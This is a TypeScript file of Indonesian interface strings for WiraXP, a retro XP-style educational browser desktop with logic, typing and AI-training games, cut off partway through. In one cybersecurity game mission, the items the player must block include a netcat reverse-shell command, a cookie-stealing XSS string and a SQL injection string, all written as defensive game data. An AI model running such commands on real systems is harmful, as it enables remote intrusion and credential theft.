import type { TranslationSchema } from './types';

export const id: TranslationSchema = {
	os: {
		start: 'Start',
		logOut: 'Keluar',
		settings: 'Pengaturan',
		leaderboard: 'Papan Peringkat',
		lockPrompt: 'Untuk memulai, klik akun pengguna Anda.',
		editProfile: 'Ubah profil',
		createNewUser: 'Buat Pengguna Baru',
		createNewUserHint: 'Klik untuk memasukkan nama',
		interactiveDesktop: 'Simulasi Desktop Interaktif',
		clickToLogOn: 'Klik untuk masuk',
		typeUsername: 'Ketik nama pengguna Anda',
		shutdownMessage: 'Sekarang aman untuk mematikan Wira One.',
		bootRestartBtn: 'Nyalakan / Mulai Ulang Sistem',
		contextMenu: {
			refresh: 'Segarkan',
			newEmptyWindow: 'Jendela Kosong Baru',
			iconSize: 'Ukuran Ikon',
			small: 'Kecil',
			medium: 'Sedang',
			large: 'Besar',
			resetIcons: 'Tata Ulang Ikon',
			closeAllWindows: 'Tutup Semua Jendela'
		},
		toast: {
			saved: 'Sesi tersimpan',
			desktopRefreshed: 'Desktop disegarkan',
			storageReset: 'Penyimpanan direset'
		}
	},
	apps: {
		notepad: 'Untitled - Notepad',
		systemInfo: 'Welcome to WiraXP',
		codeTyper: 'CodeTyper.exe',
		conveyorAi: 'ConveyorAI.exe',
		settings: 'Pengaturan',
		leaderboard: 'Scoreboard.exe - Hall of Fame',
		regexDetective: 'RegexDetective.exe',
		logicLab: 'LogicLab.exe',
		roadmapQuest: 'RoadmapQuest.exe',
		wiraTunes: 'WiraTunes.exe'
	},
	settings: {
		title: 'Pengaturan',
		userNameLabel: 'Nama Pengguna',
		userNameDesc: 'Ubah nama tampilan Anda di Start Menu dan Layar Kunci.',
		applyBtn: 'Terapkan',
		savedFeedback: 'Tersimpan',
		soundEffectsLabel: 'Efek Suara',
		soundEffectsDesc: 'Aktifkan atau nonaktifkan efek suara aplikasi.',
		windowAnimationsLabel: 'Animasi Jendela',
		windowAnimationsDesc: 'Aktifkan transisi halus saat membuka, menutup, dan mengecilkan jendela.',
		languageLabel: 'Bahasa',
		languageDesc: 'Pilih bahasa tampilan yang Anda inginkan.',
		english: 'English (en)',
		indonesian: 'Bahasa Indonesia (id)',
		autoSaveNotice: 'Preferensi disimpan secara otomatis.'
	},
	welcome: {
		title: 'Selamat Datang di WiraXP',
		bannerSubtitle: 'Lingkungan Desktop Retro Interaktif & Arkade Pengembang',
		tourTab: 'Tur',
		appsTab: 'Aplikasi',
		specsTab: 'Spesifikasi',
		creditsTab: 'Kredit',
		showOnStartup: 'Tampilkan layar Selamat Datang saat mulai',
		feedbackBtn: 'Kritik & Saran',
		feedbackModalTitle: 'Kritik & Saran',
		feedbackModalDesc: 'Bagikan pendapat, saran, atau laporkan bug yang Anda temukan di WiraXP.',
		nameLabel: 'Nama Anda',
		messageLabel: 'Pesan',
		sendBtn: 'Kirim Masukan',
		cancelBtn: 'Batal',
		sending: 'Mengirim...',
		tourIntroTitle: 'Jelajahi Ekosistem WiraXP Luna Desktop',
		tourIntroBody: 'Selamat datang di simulator OS Windows XP retro yang interaktif. Selesaikan tantangan logika, asah keahlian regex, raih skor arcade, dan nikmati nostalgia komputasi klasik langsung di browser.',
		tourFeatures: [
			{
				badge: 'Arkade Pengembang',
				title: 'Arena CS & Dev Bergaya Game',
				body: 'Latih skill coding dan sains komputasi lewat 5 lab interaktif: gerbang logika biner, regex forensik, skill tree roadmap, kecepatan mengetik, dan pelatihan model AI.',
				actionLabel: 'Buka Lab Arkade'
			},
			{
				badge: 'Papan Peringkat Cloud',
				title: 'Hall of Fame Arkade Global',
				body: 'Skor setiap puzzle otomatis tersinkronisasi ke server cloud database secara real-time. Tandingkan kecepatan dan efisiensimu dengan pemain lain di Scoreboard.exe.',
				actionLabel: 'Lihat Papan Skor'
			},
			{
				badge: 'Multitasking Desktop',
				title: 'Sistem Jendela Klasik Windows XP',
				body: 'Geser titlebar, ubah ukuran tepi jendela, maksimalkan jendela ganda, serta minimalkan ke taskbar bawah. Semua jendela berjalan secara mandiri dalam browser.',
				actionLabel: 'Jelajahi Program'
			},
			{
				badge: 'Mesin Simpan Otomatis',
				title: 'Penyimpanan Browser Tanpa Hambatan',
				body: 'Tata letak ikon desktop, preferensi nama, tema, dan riwayat skor tersimpan otomatis di localStorage tanpa perlu registrasi manual.',
				actionLabel: 'Buka Pengaturan'
			}
		],
		quickStartPrompt: 'Siap memecahkan teka-teki kunci brankas digital pertama?',
		playLogicLab: 'Main LogicLab.exe',
		totalInstalledApps: 'Total Aplikasi Terpasang:',
		layout: 'Tata Letak:',
		grid: 'Kotak',
		list: 'Daftar',
		launch: 'Buka',
		systemSpecsTitle: 'Sistem Operasi WiraXP',
		registeredTo: 'Terdaftar untuk:',
		shellEngine: 'Mesin Shell:',
		displayTheme: 'Tema Tampilan:',
		storageBackend: 'Penyimpanan:',
		openWindows: 'Jendela Terbuka:',
		active: 'aktif',
		openSettings: 'Buka Pengaturan',
		leaderboard: 'Papan Peringkat',
		createdBy: 'WiraXP dibuat oleh:',
		editionLabel: 'Edisi Profesional',
		wldnzQuote: 'Untuk seluruh rekan mahasiswa baru, siswa/i, maupun siapa saja yang baru mulai belajar informatika—semoga WiraXP bisa bantu kalian memahami hal-hal basic seputar informatika. Terima kasih!',
		pefiyeQuote: 'Tujuan WiraXP adalah membantu orang memahami gambaran umum pemrograman melalui program-program yang seru dan interaktif.',
		cooldownDaily: (h: number) => `Anda sudah mengirimkan kritik & saran hari ini. Silakan coba lagi dalam ~${h} jam.`,
		cooldownWeekly: (d: number) => `Batas mingguan tercapai (maks 3x seminggu). Silakan coba lagi dalam ~${d} hari.`,
		emptyMessageError: 'Tuliskan kritik atau saranmu terlebih dahulu sebelum mengirim.',
		feedbackSuccessTitle: 'Kritik & Saran Terkirim!',
		feedbackSuccessMsg: (name: string) => `Terima kasih, ${name}! Masukanmu sangat berharga untuk pengembangan ekosistem WiraXP.`,
		feedbackErrorTitle: 'Pengiriman Terhambat',
		feedbackSavedLocal: 'Masukanmu berhasil disimpan di perangkat ini dan akan disinkronkan saat terhubung kembali.',
		feedbackNameLabel: 'Nama Pengirim',
		feedbackMsgLabel: 'Kritik, Saran, atau Ide Fitur',
		feedbackPlaceholder: 'Tuliskan masukanmu di sini...',
		cancel: 'Batalkan',
		send: 'Kirim',
		anonymous: 'Anonim',
		welcomeTo: 'Selamat Datang di',
		defaultTagline: 'Aplikasi desktop',
		versionInfo: 'Versi 2026 (Build 2600.xpsp_client)',
		themeValue: 'Windows XP Luna (Biru)',
		storageValue: 'LocalStorage (`wira_one_save`) + Penyimpanan Cloud',
		techNote:
			'WiraXP dirancang dengan arsitektur web modern (Svelte 5 Runes) berpadu sentuhan nostalgia retro. AI dimanfaatkan sebagai partner riset dan asisten pengembangan kode secara etis. Seluruh streaming musik diputar via integrasi API resmi pihak ketiga.',
		closeBtn: 'Tutup',
		okBtn: 'OK',
		appSummaries: {
			'logic-lab': {
				tagline: 'Rangkai gerbang logika biner & buka 20 sirkuit brankas rahasia.',
				badge: 'Selesai'
			},
			'regex-detective': {
				tagline: 'Periksa log forensik server menggunakan Regular Expression.',
				badge: 'Kasus'
			},
			'code-typer': {
				tagline: 'Uji kecepatan mengetik developer di 5 bahasa & mode Survival.',
				badge: 'XP'
			},
			'conveyor-ai': {
				tagline: 'Saring aliran data training & kalahkan inferensi boss AI.',
				badge: 'Boss'
			},
			'roadmap-quest': {
				tagline: 'Petualangan skill-tree web developer melintasi Frontend, Backend & DevOps.',
				badge: 'Stasiun'
			},
			leaderboard: {
				tagline: 'Skor arcade Hall of Fame tersinkron ke database cloud global.',
				badge: 'Peringkat Global'
			},
			'wira-tunes': {
				tagline: 'Synthesizer audio MP3 retro dengan skin media player klasik XP.',
				badge: 'Pemutar Audio'
			},
			notepad: {
				tagline: 'Editor teks klasik dengan stempel waktu F5 & ekspor .txt.',
				badge: 'Utilitas'
			},
			settings: {
				tagline: 'Personalisasi nama pengguna, wallpaper, audio, dan tema sistem.',
				badge: 'Panel Kontrol'
			}
		}
	},
	notepad: {
		untitled: 'Untitled - Notepad',
		fileMenu: 'Berkas',
		newFile: 'Baru',
		saveAs: 'Simpan Sebagai...',
		exit: 'Keluar',
		editMenu: 'Edit',
		selectAll: 'Pilih Semua',
		timeDate: 'Waktu/Tanggal',
		clearAll: 'Hapus Semua',
		formatMenu: 'Format',
		wordWrap: 'Bungkus Teks',
		charCount: (n: number) => `${n} karakter`,
		cursorPos: (ln: number, col: number) => `Brs ${ln}, Kol ${col}`
	},
	conveyorAi: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset semua level, skor & tutorial?',
		confirmBtn: 'Konfirmasi',
		cancelBtn: 'Batal',
		abortBtn: 'Batalkan',
		startMission: 'Mulai Misi',
		locked: 'Terkunci',
		unlocked: 'Terbuka',
		score: 'Skor',
		accuracy: 'Akurasi',
		accuracyRate: 'Tingkat Akurasi',
		bestScore: 'Skor Terbaik',
		bestAccuracy: 'Akurasi Terbaik',
		trainedAccuracy: 'Akurasi Terlatih',
		attacks: 'Menyerang!',
		phaseSelectTitle: 'Pilih Misi',
		phaseSelectSubtitle: 'Pilih tantangan pemilahan data pipeline AI',
		datasetCleanliness: 'Kebersihan Dataset',
		feedTheAi: 'Beri Makan AI Core',
		cleanTokensNeeded: 'Token bersih dibutuhkan sebelum waktu habis',
		dragTokensHint: 'Tarik token data bersih ke dalam corong AI Core. Biarkan noise kontaminasi lewat.',
		inferenceDefense: 't = 0s • Uji Pertahanan Inferensi',
		resultsTitle: 'Debriefing Misi',
		missionPassed: 'Misi Berhasil!',
		missionFailed: 'Misi Gagal',
		playAgain: 'Main Lagi',
		nextMission: 'Misi Berikutnya',
		headerTitle: 'ConveyorAI',
		headerSubtitle: 'Latih AI dengan data terverifikasi dan pastikan data palsu tidak masuk',
		streak: 'Beruntun:',
		clearedBadge: 'SELESAI',
		lockedBadge: 'TERKUNCI',
		unlockRequirement: (lv: number) => `Kalahkan Lv.${lv} untuk Membuka`,
		tutorialTitle: 'Panduan:',
		tutorialText:
			'Biarkan data bersih masuk ke AI Core — tarik & lepas (atau ketuk) data beracun ke Karantina!',
		aiCore: 'AI Core',
		modelError: 'KESALAHAN MODEL',
		pending: 'MENUNGGU...',
		laser: 'LASER:',
		bossDefeatedTitle: (boss: string) => `${boss} Berhasil Dikalahkan!`,
		modelCrashTitle: (reason: string) => `Kerusakan Model: ${reason}`,
		defenseSuccessDesc: 'Laser firewall melumpuhkan seluruh 5 serangan inferensi.',
		defenseFailedDesc: (acc: number, threshold: number) => `Akurasi (${acc}%) di bawah batas minimum ${threshold}%.`,
		maxStreak: 'Beruntun Maks:',
		correct: 'Benar:',
		mistakes: 'Salah:',
		bossBonus: 'Bonus Boss:',
		finalScore: 'Skor Akhir:',
		nextBtn: 'Lanjut',
		skipBtn: 'Lewati',
		bossThresholdTitle: (threshold: number) => `Batas Boss ${threshold}%`,
		laneLabel: (lane: number) => `JALUR ${lane}`,
		lanesSpeedLabel: (lanes: number, speed: string) => `${lanes} JALUR • ${speed}x`,
		quarantineZone: 'Buang ke Karantina (Tarik Data Beracun ke Sini)',
		dmgPopup: '-50 RUSAK!',
		purgedPopup: 'Dikarantina!',
		goodLostPopup: '-50 Data Bersih!',
		difficulty: {
			Standard: 'Standar',
			Elevated: 'Tinggi',
			Critical: 'Kritis'
		},
		failureReasons: {
			Overfitting: 'Overfitting',
			Underfitting: 'Underfitting'
		},
		missions: {
			'spam-detector': {
				name: 'AI Detektor Spam',
				subtitle: 'Saring phishing & penipuan kripto dari lalu lintas kotak masuk yang sah.',
				bossName: 'Penguasa PhishNet',
				cleanTokens: [
					{ label: 'Struk Pesanan', category: 'Transaksi' },
					{ label: 'Standup Tim', category: 'Internal' },
					{ label: 'Faktur Terverifikasi', category: 'Keuangan' },
					{ label: 'Jadwal Penerbangan', category: 'Perjalanan' },
					{ label: 'Reset Kata Sandi', category: 'Autentikasi' },
					{ label: 'Ringkasan Mingguan', category: 'Buletin' }
				],
				toxicTokens: [
					{ label: 'Kripto Gratis!!!', category: 'Penipuan' },
					{ label: 'Klaim $5000 Sekarang', category: 'Phishing' },
					{ label: 'Transfer Mendesak', category: 'Penipuan' },
					{ label: 'Jomblo di Sekitarmu', category: 'Spam' },
					{ label: 'Klik_Menang.exe', category: 'Malware' },
					{ label: 'Akun Ditangguhkan!!', category: 'Palsu' }
				],
				bossPrompts: [
					{ prompt: 'Masuk: "Kripto Gratis!!! Kirim 1 ETH"', expectedAction: 'Karantina Spam' },
					{ prompt: 'Masuk: "Faktur Terverifikasi #4092"', expectedAction: 'Kirim ke Kotak Masuk' },
					{ prompt: 'Masuk: "Lampiran Klik_Menang.exe"', expectedAction: 'Blokir Payload' },
					{ prompt: 'Masuk: "Catatan Standup Tim"', expectedAction: 'Kirim ke Kotak Masuk' },
					{ prompt: 'Masuk: "Transfer Dana Mendesak"', expectedAction: 'Tandai Phishing' }
				]
			},
			'cyber-guard': {
				name: 'AI Penjaga Keamanan Siber',
				subtitle: 'Periksa paket jaringan langsung dan lumpuhkan eksploitasi zero-day.',
				bossName: 'Boss Kebocoran Data',
				cleanTokens: [
					{ label: 'SSL Terverifikasi', category: 'TLS 1.3' },
					{ label: 'Paket Bersih', category: 'TCP/443' },
					{ label: 'JWT Bertanda Tangan', category: 'Autentikasi' },
					{ label: 'Jabat Tangan 2FA', category: 'MFA' },
					{ label: 'DNSSEC Valid', category: 'DNS' },
					{ label: 'Ping Sehat 200', category: 'HTTP' }
				],
				toxicTokens: [
					{ label: 'Injeksi SQL', category: 'Eksploitasi' },
					{ label: 'XSS <script>', category: 'Injeksi' },
					{ label: 'Banjir SYN', category: 'DDoS' },
					{ label: 'Reverse Shell', category: 'RCE' },
					{ label: 'Pemalsuan MITM', category: 'Manipulasi' },
					{ label: 'Buffer Overflow', category: 'Memori' }
				],
				bossPrompts: [
					{ prompt: 'Uji: "SELECT * FROM users WHERE 1=1"', expectedAction: 'Tolak SQLi' },
					{ prompt: 'Uji: "SSL Terverifikasi TLS 1.3"', expectedAction: 'Izinkan Lalu Lintas' },
					{ prompt: 'Uji: "<script>stealCookies()</script>"', expectedAction: 'Sanitasi XSS' },
					{ prompt: 'Uji: "JWT Bertanda Tangan + 2FA"', expectedAction: 'Berikan Sesi' },
					{ prompt: 'Uji: "nc -e /bin/sh 10.0.0.9"', expectedAction: 'Putus Reverse Shell' }
				]
			},
			'medical-ai': {
				name: 'AI Diagnosis Medis',
				subtitle: 'Kurasi diagnostik klinis sambil membuang sampel rusak & bias.',
				bossName: 'Hydra Pergeseran Artefak',
				cleanTokens: [
					{ label: 'MRI Terkalibrasi', category: 'Pencitraan' },
					{ label: 'Lab Teruji Sejawat', category: 'Patologi' },
					{ label: 'Telemetri Vital', category: 'EKG' },
					{ label: 'Rekam Anonim', category: 'HIPAA' },
					{ label: 'Biopsi Terverifikasi', category: 'Onkologi' },
					{ label: 'Kohort Kontrol', category: 'Uji Klinis' }
				],
				toxicTokens: [
					{ label: 'Rontgen Rusak', category: 'Artefak' },
					{ label: 'Kohort Bias', category: 'Ketimpangan' },
					{ label: 'Sampel Tanpa Label', category: 'Noise' },
					{ label: 'Drift Sensor +99', category: 'Gangguan' },
					{ label: 'Rekam Duplikat', category: 'Kebocoran' },
					{ label: 'Catatan Halusinasi', category: 'Rusak' }
				],
				bossPrompts: [
					{ prompt: 'Pindai: "Rontgen Rusak (buram gerak)"', expectedAction: 'Tolak Sampel' },
					{ prompt: 'Pindai: "Irisan MRI Terkalibrasi #14"', expectedAction: 'Jalankan Inferensi' },
					{ prompt: 'Pindai: "Kohort Bias (n=3)"', expectedAction: 'Tandai Ketimpangan Data' },
					{ prompt: 'Pindai: "Penanda Biopsi Terverifikasi"', expectedAction: 'Konfirmasi Diagnosis' },
					{ prompt: 'Pindai: "Drift Sensor +99°C"', expectedAction: 'Kalibrasi Ulang Sensor' }
				]
			}
		}
	},
	codeTyper: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset semua statistik, XP & papan peringkat?',
		confirmBtn: 'Konfirmasi',
		cancelBtn: 'Batal',
		language: 'Bahasa',
		difficulty: 'Kesulitan',
		mode: 'Mode',
		health: 'Darah',
		time: 'Waktu',
		wpm: 'WPM',
		accuracy: 'Akurasi',
		typos: 'Salah Ketik',
		xp: 'XP',
		score: 'Skor',
		startTypingHint: 'Klik area kode dan mulai mengetik. Waktu mulai pada ketikan pertama. Spasi/tab otomatis disisipkan saat Enter.',
		postRunCard: 'Kartu Edukasi Akhir Permainan',
		codeBreakdown: 'Ulasan Kode',
		novice: 'Pemula',
		intermediate: 'Menengah',
		hardcore: 'Hardcore',
		sprint30s: 'Sprint 30d',
		sprint60s: 'Sprint 60d',
		survival: 'Survival',
		startBtn: 'Mulai',
		runningBtn: 'Berjalan...',
		newRunBtn: 'Mulai Ulang',
		leaderboardSubmit: 'Kirim ke Papan Peringkat:',
		namePlaceholder: 'Nama Anda',
		submitBtn: 'Kirim'
	},
	logicLab: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset semua progres eksperimen dan skor?',
		confirmBtn: 'Konfirmasi',
		cancelBtn: 'Batal',
		archiveTitle: 'Arsip Blueprint Eksperimen',
		blueprintSubtitle: 'Pilih tantangan sirkuit logika biner untuk diperiksa, dirangkai, dan diverifikasi.',
		searchPlaceholder: 'Cari eksperimen atau kode...',
		filterAll: 'Semua Level',
		filterSolved: 'Terselesaikan',
		filterUnlocked: 'Tersedia',
		taskPaneTitle: 'TASK PANE',
		technicianProfile: 'Profil Teknisi Lab',
		totalScore: 'Total Skor',
		completed: 'Terselesaikan',
		currentLevel: 'Level Saat Ini',
		openExperiment: 'Buka Eksperimen',
		solvedStatus: 'SOLVED',
		lockedStatus: 'TERKUNCI',
		toolboxTitle: 'Logic Gates Toolbox',
		componentLibrary: 'Pustaka Komponen',
		missionBriefingTitle: 'Arahan Misi & Objektif',
		handbookTitle: 'Logic Gates 101 Handbook',
		handbookBtn: 'Buka Logic Gates 101 Handbook',
		closeHandbook: 'Tutup Buku Panduan',
		verifyBtn: 'Verifikasi & Kunci Brankas',
		backToArchive: 'Kembali ke Arsip',
		nextLevel: 'Eksperimen Selanjutnya',
		retryLevel: 'Coba Lagi',
		victoryTitle: 'Eksperimen Berhasil Terverifikasi!',
		objectiveLabel: 'Misi Eksperimen',
		targetSummaryLabel: 'Ringkasan Target',
		truthTableLabel: 'Tabel Kebenaran Target',
		liveOutput: 'OUTPUT LANGSUNG',
		parWires: (count: number, par: number) => `Par: ${count}/${par} kabel`,
		targetLabel: 'Target:',
		truthTable: 'TABEL KEBENARAN',
		feedback: {
			connectGate: 'Tarik gerbang logika dari Toolbox dan hubungkan ke Secret Vault Lock.',
			forbiddenGate: (gates: string) => `Aturan misi melarang penggunaan gerbang ${gates}!`,
			requiredGate: (gates: string) => `Pastikan gerbang ${gates} terhubung ke Secret Vault Lock!`,
			truthTableMismatch: 'Logika tabel kebenaran belum sesuai. Periksa kembali susunan gerbang & kabel!',
			adjustSwitches: 'Rangkaian sudah benar! Atur posisi sakelar agar output bernilai 1 untuk membuka brankas.',
			circuitVerified: 'CIRCUIT VERIFIED! Output HIGH (1) tercapai & Brankas Rahasia terbuka!'
		},
		componentsCount: (n: number) => `${n} komponen`,
		wiresCount: (n: number) => `${n} kabel`,
		experiments: {
			1: {
				title: 'First Spark (AND Gate)',
				objective: 'Hubungkan Switch A dan Switch B ke gerbang AND, lalu tarik 1 kabel dari output AND ke Secret Vault Lock agar terbuka saat kedua sakelar ON (1).',
				hint: 'Sambungkan Switch A & Switch B ke 2 pin input AND Gate, lalu sambungkan 1 pin output AND Gate langsung ke Secret Vault Lock. Pastikan kedua sakelar bernilai 1.'
			},
			2: {
				title: 'Emergency Route (OR Gate)',
				objective: 'Bangun jalur alarm darurat menggunakan gerbang OR agar Secret Vault terbuka jika SALAH SATU sensor (Switch A atau Switch B) aktif (1).',
				hint: 'Sambungkan Switch A dan Switch B ke input OR Gate, lalu tarik 1 kabel dari output OR Gate ke Secret Vault Lock. Nyalakan minimal satu sakelar.'
			},
			3: {
				title: 'The Signal Inverter (NOT Gate)',
				objective: 'Balikkan sinyal sensor alarm (Switch B) menggunakan gerbang NOT sehingga brankas terbuka saat sensor trigger bernilai 0.',
				hint: 'Switch A adalah input pengecoh. Hubungkan Switch B ke input NOT Gate, lalu output NOT Gate ke Secret Vault Lock, dan pastikan Switch B bernilai 0.'
			},
			4: {
				title: 'Dual Security Key (XOR Gate)',
				objective: 'Rangkai kunci keamanan eksklusif menggunakan gerbang XOR agar brankas terbuka HANYA jika Switch A dan Switch B memiliki status BERBEDA (1 dan 0).',
				hint: 'Gunakan XOR Gate untuk membandingkan Switch A dan Switch B, lalu tarik outputnya ke Secret Vault Lock.'
			},
			5: {
				title: 'Combo Lock Primer (XOR + AND)',
				objective: 'Gabungkan gerbang XOR dan AND: Switch A dan B harus BERBEDA (A ⊕ B), DAN Master Override Switch C harus aktif (1)!',
				hint: 'Hubungkan Switch A & B ke XOR Gate (U1). Lalu hubungkan output U1 dan Switch C ke AND Gate (U2), kemudian arahkan ke Secret Vault Lock!'
			},
			6: {
				title: 'The NAND Gate (Empty Board)',
				objective: 'Kanvas kini kosong! Ambil gerbang NAND dari Toolbox di kiri dan rangkai agar brankas terkunci (0) HANYA jika Switch A dan B keduanya bernilai 1.',
				hint: 'Klik atau drag [NAND Gate] dari Component Toolbox di panel kiri, hubungkan Switch A & B ke input NAND, lalu output NAND ke Secret Vault Lock.'
			},
			7: {
				title: 'The NOR Gate (Zero-State Lock)',
				objective: 'Ambil gerbang NOR dari Toolbox dan rangkai agar brankas terbuka (1) HANYA ketika kedua sakelar (Switch A dan Switch B) dalam posisi OFF (0).',
				hint: 'Tarik [NOR Gate] ke papan sirkuit, hubungkan Switch A dan Switch B ke input NOR, dan pastikan kedua sakelar bernilai 0.'
			},
			8: {
				title: '3-Way Security Interlock',
				objective: 'Brankas membutuhkan otorisasi 3 kunci sekaligus! Rangkai dua gerbang AND secara berantai agar brankas terbuka hanya jika Switch A, B, dan C semuanya ON (1).',
				hint: 'Ambil 2 buah [AND Gate]. Gabungkan Switch A & B ke AND pertama, lalu gabungkan output AND pertama dengan Switch C ke AND kedua.'
			},
			9: {
				title: 'The Equality Key (XNOR Gate)',
				objective: 'Gunakan gerbang XNOR untuk mendeteksi kesamaan sinyal: brankas terbuka (1) apabila Switch A dan Switch B memiliki nilai yang SAMA (0-0 atau 1-1).',
				hint: 'Ambil [XNOR Gate] dari Toolbox, sambungkan Switch A & B ke inputnya, lalu arahkan output XNOR ke Secret Vault Lock.'
			},
			10: {
				title: 'Override Protocol',
				objective: 'Kunci Utama (Switch A) wajib aktif (1), disertai minimal salah satu dari kunci cadangan (Switch B atau Switch C).',
				hint: 'Gunakan [OR Gate] untuk menggabungkan Switch B dan C terlebih dahulu, lalu gabungkan output OR tersebut dengan Switch A menggunakan [AND Gate].'
			},
			11: {
				title: 'De Morgan',
				objective: 'Bangun logika yang identik dengan gerbang NAND (¬(A · B)) TANPA memakai gerbang NAND! Gunakan Hukum De Morgan: balikkan A dan B dengan NOT, lalu gabungkan dengan OR.',
				hint: 'Ambil 2 buah [NOT Gate] untuk membalikkan Switch A dan Switch B, lalu masukkan kedua hasil balikan tersebut ke 1 buah [OR Gate]!'
			},
			12: {
				title: 'Majority Vote System',
				objective: 'Brankas dewan keamanan terbuka jika MAYORITAS (minimal 2 dari 3) sakelar A, B, dan C bernilai ON (1).',
				hint: 'Cek tiga pasangan dengan 3 gerbang AND: (A AND B), (B AND C), dan (A AND C). Lalu gabungkan ketiganya menggunakan 2 gerbang OR!'
			},
			13: {
				title: 'Odd Parity Checker',
				objective: 'Rangkai detektor paritas ganjil: brankas terbuka HANYA jika jumlah sakelar yang menyala (1) berjumlah GANJIL (1 sakelar atau 3 sakelar).',
				hint: 'Gunakan 2 buah [XOR Gate] secara berantai: hubungkan A & B ke XOR pertama, lalu outputnya dan C ke XOR kedua.'
			},
			14: {
				title: 'The Implication Rule (A → B)',
				objective: 'Terapkan aturan logika implikasi "JIKA A aktif (1), MAKA B wajib aktif (1)". Brankas hanya terkunci (0) jika A=1 tetapi B=0.',
				hint: 'Balikkan Switch A menggunakan [NOT Gate], lalu gabungkan hasilnya dengan Switch B menggunakan [OR Gate].'
			},
			15: {
				title: 'MID-BOSS: 2-to-1 Data Selector',
				objective: 'Bangun sirkuit Multiplexer (MUX)! Switch C bertindak sebagai pemilih jalur: jika C=0 maka Vault mengikuti Switch A; jika C=1 maka Vault mengikuti Switch B.',
				hint: 'Jalur 1: hubungkan Switch A dan hasil [NOT Switch C] ke [AND Gate 1]. Jalur 2: hubungkan Switch B dan Switch C ke [AND Gate 2]. Gabungkan kedua output AND ke [OR Gate]!'
			},
			16: {
				title: '4-Way Sector Access',
				objective: 'Brankas terbuka jika Sektor Utara (Switch A & B) keduanya aktif, ATAU Sektor Selatan (Switch C & D) keduanya aktif.',
				hint: 'Gunakan 2 [AND Gate] untuk pasangan (A,B) dan (C,D), lalu gabungkan kedua outputnya dengan 1 [OR Gate].'
			},
			17: {
				title: 'The Traitor Switch',
				objective: 'Ketiga agen (Switch A, B, dan C) harus aktif (1), TETAPI Switch D (sabotase) wajib dalam kondisi mati (0)!',
				hint: 'Balikkan Switch D dengan [NOT Gate], lalu gabungkan A, B, C, dan hasil NOT D menggunakan 3 gerbang [AND] berantai.'
			},
			18: {
				title: 'Even Parity Lock (4-Bit)',
				objective: 'Kunci paritas genap 4-bit: brankas terbuka (1) apabila jumlah sakelar yang menyala (1) dari A, B, C, D berjumlah GENAP (0, 2, atau 4 sakelar).',
				hint: 'Gunakan 3 gerbang [XNOR] secara berantai: XNOR(A, B), lalu XNOR dengan C, lalu XNOR dengan D (atau XOR berantai diakhiri NOT/XNOR).'
			},
			19: {
				title: 'The Magnitude Comparator (A > B)',
				objective: 'Bangun komparator biner 1-bit: brankas terbuka HANYA jika nilai Switch A lebih besar daripada Switch B (A = 1 dan B = 0).',
				hint: 'Balikkan Switch B menggunakan [NOT Gate], lalu gabungkan Switch A dan hasil balikan B menggunakan [AND Gate].'
			},
			20: {
				title: 'FINAL BOSS: Master Egg Cipher',
				objective: 'Ujian terakhir Chief Architect! Bobol Master Egg Cipher dengan syarat: pasangan (A ≠ B) DAN pasangan (C ≠ D) DAN Master Key E wajib aktif (1)!',
				hint: '1) Hubungkan A & B ke [XOR 1]. 2) Hubungkan C & D ke [XOR 2]. 3) Gabungkan kedua output XOR dengan [AND 1]. 4) Gabungkan hasilnya dengan Switch E memakai [AND 2] menuju Master Vault!'
			}
		},
		showTaskPane: 'Tampilkan Panel Tugas',
		hideTaskPane: 'Sembunyikan Panel Tugas',
		showTasks: 'Tampilkan Tugas',
		hideTasks: 'Sembunyikan Tugas',
		openTaskPaneTitle: 'Buka Panel Tugas',
		addressLabel: 'Alamat',
		searchEnginePlaceholder: 'Cari kasus / gate (NAND, MUX)...',
		circuitArchiveHeader: 'Arsip Eksperimen Sirkuit (20 Misi)',
		showingBlueprints: (filtered: number, total: number) => `Menampilkan ${filtered} dari ${total} blueprint sirkuit.`,
		filterSemua: 'Semua',
		filterTerbuka: 'Terbuka',
		filterSelesai: 'Selesai',
		noExperimentsFound: (query: string) => `Tidak ada eksperimen yang cocok dengan pencarian "${query}".`,
		resetSearchFilter: 'Reset Filter Pencarian',
		badgeSolved: (score: number) => `[ SELESAI - ${score.toLocaleString()} pts ]`,
		badgeReady: '[ SIAP DIRAKIT ]',
		badgeLocked: (prevId: number) => `[ TERKUNCI - Selesaikan Exp ${prevId} ]`,
		replayLab: 'Main Ulang Lab',
		openCircuitLab: 'Buka Lab Sirkuit',
		labTechnicianProfile: 'Profil Teknisi Lab',
		technicianOnDuty: 'Teknisi Bertugas:',
		totalLogicScore: 'Total Skor Logika:',
		circuitsSolved: 'Sirkuit Selesai:',
		percentComplete: (pct: number) => `${pct}% selesai`,
		quickLinksTitle: 'Tautan Cepat & Alat Lab',
		launchSandbox: 'Buka Sandbox',
		gatesHandbook: 'Buku Panduan Gerbang 101',
		minimizeSection: 'Perkecil bagian',
		expandSection: 'Perluas bagian',
		levelBadge: (lvl: string | number) => `LEVEL ${lvl}`,
		progressInfoTitle: 'Info Progres:',
		progressInfoBody: 'Lv 1–5: Lab Terpandu • Lv 6–20: Papan Kosong • Lv 15 & 20: Tahap Bos.',
		toolbar: {
			archive: 'Arsip',
			puzzleMode: 'Mode Puzzle',
			freeplaySandbox: 'Sandbox Bebas',
			run: 'JALANKAN',
			pause: 'JEDA',
			resetWires: 'RESET KABEL',
			clear: 'Hapus',
			voltageLabel: 'Tegangan:',
			voltageActive: '5.0V AKTIF',
			voltageStandby: '5.0V SIAGA',
			handbookTooltip: 'Buka Buku Panduan Gerbang Logika 101'
		},
		menu: {
			file: 'File',
			newSandbox: 'Sirkuit Sandbox Baru',
			openArchive: 'Buka Arsip Eksperimen...',
			exitDesktop: 'Keluar ke Desktop WiraXP',
			edit: 'Edit',
			resetWires: 'Reset Semua Kabel',
			resetBoard: 'Reset Tata Letak Papan',
			circuit: 'Sirkuit',
			puzzleExperiments: (count: number) => `Eksperimen Puzzle (${count})`,
			freeplaySandbox: 'Lab Sandbox Bebas',
			simulation: 'Simulasi',
			runSim: 'Jalankan Simulasi',
			pauseSim: 'Jeda Simulasi',
			help: 'Bantuan',
			handbook: 'Buku Panduan Gerbang Logika 101'
		},
		toolbox: {
			sandboxBadge: '∞ BEBAS',
			gatesBadge: '7 GERBANG',
			collapseTitle: 'Lipat Toolbox',
			expandTitle: 'Buka Toolbox Komponen',
